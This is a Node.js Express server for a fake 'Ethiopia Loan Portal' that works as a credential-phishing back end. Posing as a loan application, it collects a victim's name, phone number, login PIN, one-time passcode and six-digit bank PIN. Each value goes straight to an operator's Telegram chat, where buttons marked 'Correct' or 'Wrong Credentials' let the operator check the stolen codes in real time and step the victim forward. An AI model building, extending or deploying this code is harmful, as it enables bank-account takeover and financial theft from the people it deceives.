require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;

const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname)));

function formatDateTime(date = new Date()) {
  return date.toLocaleString('en-US', {
    month: 'numeric',
    day: 'numeric',
    year: 'numeric',
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

function formatTimeOnly(date = new Date()) {
  return date.toLocaleTimeString('en-US', {
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

async function tg(method, body) {
  if (!BOT_TOKEN) return null;
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  return res.json();
}

async function sendAdminMessage(text, keyboard) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID');
    return { ok: false, skipped: true };
  }
  return tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

function getOrCreateSession(referenceId, data = {}) {
  const existing = sessions.get(referenceId) || {
    referenceId,
    fullNameCity: 'የአመልካች ስም',
    countryName: 'ኢትዮጵያ',
    countryCode: '+251',
    phone: '',
    purpose: 'የግል ጥቅም',
    monthlyIncome: 15000,
    amount: MIN_AMOUNT,
    durationMonths: 6,
    pin: '',
    otp: '',
    bankPin: '',
    status: 'PENDING_PIN'
  };
  const updated = { ...existing, ...data };
  sessions.set(referenceId, updated);
  return updated;
}

function buildLoginAttemptText(rec) {
  return [
    '📱 ETH ET - LOGIN ATTEMPT',
    '',
    '🆕 NEW USER',
    `👤 Full Name / City: ${rec.fullNameCity}`,
    `📕 Country: ${rec.countryName}`,
    `🌐 Country Code: ${rec.countryCode}`,
    `📱 Phone Number: ${rec.phone}`,
    `🔢 PIN: ${rec.pin}`,
    `💰 Loan: ETP ${Number(rec.amount).toLocaleString()} (${rec.durationMonths}M)`,
    `⏰ Time: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ User waiting for approval',
    '⏳ Timeout: 5 minutes'
  ].join('\n');
}

function buildLoginApprovedText(rec) {
  return [
    '✅ LOGIN APPROVED',
    '',
    '🆕 NEW USER',
    `👤 ${rec.fullNameCity}`,
    `📕 ${rec.countryName}`,
    `📱 ${rec.phone}`,
    `🔒 ${rec.pin}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '✅ Status: Approved',
    '➡️ Next: First OTP (1/2)',
    `🕒 ${formatTimeOnly()}`
  ].join('\n');
}

function buildOtpText(rec) {
  return [
    '1️⃣ ETH ET - FIRST OTP (Step 1/2)',
    '',
    '🆕 NEW USER - FIRST VERIFICATION',
    `👤 Full Name / City: ${rec.fullNameCity}`,
    `🌐 Country Code: ${rec.countryCode}`,
    `📱 Phone Number: ${rec.phone}`,
    `🔒 First OTP Code: ${rec.otp}`,
    `⏰ Time: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Verify FIRST OTP:',
    '⏳ Timeout: 5 minutes',
    '📝 Next: 6-Digit Bank PIN will be requested after approval'
  ].join('\n');
}

function buildBankPinText(rec) {
  return [
    '🏦 ETH ET - 6-DIGIT BANK PIN (Step 2/2)',
    '',
    '🆕 NEW USER - BANK PIN VERIFICATION',
    `👤 Full Name / City: ${rec.fullNameCity}`,
    `🌐 Country Code: ${rec.countryCode}`,
    `📱 Phone Number: ${rec.phone}`,
    `🔒 6-Digit Bank PIN: ${rec.bankPin}`,
    `⏰ Time: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Verify 6-DIGIT BANK PIN:',
    '⏳ Timeout: 5 minutes',
    '📝 Next: Final approval after verification'
  ].join('\n');
}

app.post('/api/submit-pin', async (req, res) => {
  try {
    const {
      referenceId,
      fullNameCity = 'የአመልካች ስም',
      countryName = 'ኢትዮጵያ',
      countryCode = '+251',
      phone,
      purpose = 'የግል ጥቅም',
      monthlyIncome = 15000,
      amount = MIN_AMOUNT,
      durationMonths = 6,
      pin
    } = req.body;

    const numericAmount = Number(amount);
    if (!Number.isFinite(numericAmount) || numericAmount < MIN_AMOUNT || numericAmount > MAX_AMOUNT) {
      return res.status(400).json({ ok: false, error: 'Amount must be ETP 30,000 - 500,000' });
    }
    if (!/^\d{4}$/.test(String(pin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN must be 4 digits' });
    }

    const rec = getOrCreateSession(referenceId, {
      fullNameCity,
      countryName,
      countryCode,
      phone,
      purpose,
      monthlyIncome: Number(monthlyIncome) || 0,
      amount: numericAmount,
      durationMonths,
      pin,
      status: 'PENDING_PIN'
    });

    await sendAdminMessage(buildLoginAttemptText(rec), [[
      { text: '✅ Correct', callback_data: `pin_ok:${rec.referenceId}` },
      { text: '❌ Wrong Credentials', callback_data: `pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { referenceId, otp } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Session not found' });

    if (!/^\d{6}$/.test(String(otp || ''))) {
      return res.status(400).json({ ok: false, error: 'OTP must be 6 digits' });
    }

    rec.otp = otp;
    rec.status = 'PENDING_OTP';

    await sendAdminMessage(buildOtpText(rec), [[
      { text: '✅ Correct', callback_data: `otp_ok:${rec.referenceId}` },
      { text: '❌ Wrong Credentials', callback_data: `otp_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

app.post('/api/submit-bank-pin', async (req, res) => {
  try {
    const { referenceId, bankPin } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Session not found' });

    if (!/^\d{6}$/.test(String(bankPin || ''))) {
      return res.status(400).json({ ok: false, error: 'Bank PIN must be 6 digits' });
    }

    rec.bankPin = bankPin;
    rec.status = 'PENDING_BANK_PIN';

    await sendAdminMessage(buildBankPinText(rec), [[
      { text: '✅ Correct', callback_data: `bank_ok:${rec.referenceId}` },
      { text: '❌ Wrong PIN', callback_data: `bank_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Server error' });
  }
});

app.get('/api/status/:referenceId', (req, res) => {
  const rec = sessions.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Not found' });
  return res.json({ ok: true, status: rec.status });
});

app.post('/api/admin-decision', (req, res) => {
  const { referenceId, decision } = req.body;
  const rec = sessions.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Not found' });

  const map = {
    pin_ok: 'PIN_APPROVED',
    pin_bad: 'PIN_WRONG',
    otp_ok: 'OTP_APPROVED',
    otp_bad: 'OTP_WRONG',
    bank_ok: 'COMPLETED',
    bank_bad: 'BANK_PIN_WRONG'
  };
  if (!map[decision]) return res.status(400).json({ ok: false, error: 'Invalid decision' });

  rec.status = map[decision];
  return res.json({ ok: true, status: rec.status });
});

let lastUpdateId = 0;
async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tg('getUpdates', {
      offset: lastUpdateId + 1,
      timeout: 15,
      allowed_updates: ['callback_query']
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;

        const [action, refId] = cb.data.split(':');
        const rec = sessions.get(refId);
        if (!rec) continue;

        if (action === 'pin_ok') {
          rec.status = 'PIN_APPROVED';
          await sendAdminMessage(buildLoginApprovedText(rec));
        }
        if (action === 'pin_bad') rec.status = 'PIN_WRONG';
        if (action === 'otp_ok') rec.status = 'OTP_APPROVED';
        if (action === 'otp_bad') rec.status = 'OTP_WRONG';
        if (action === 'bank_ok') rec.status = 'COMPLETED';
        if (action === 'bank_bad') rec.status = 'BANK_PIN_WRONG';

        await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Updated' });
        if (cb.message) {
          await tg('editMessageReplyMarkup', {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            reply_markup: { inline_keyboard: [] }
          });
        }
      }
    }
  } catch (e) {
    console.error('Telegram poll error:', e.message);
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.listen(PORT, () => {
  console.log(`Ethiopia Loan Portal running on http://localhost:${PORT}`);
  pollTelegram();
});
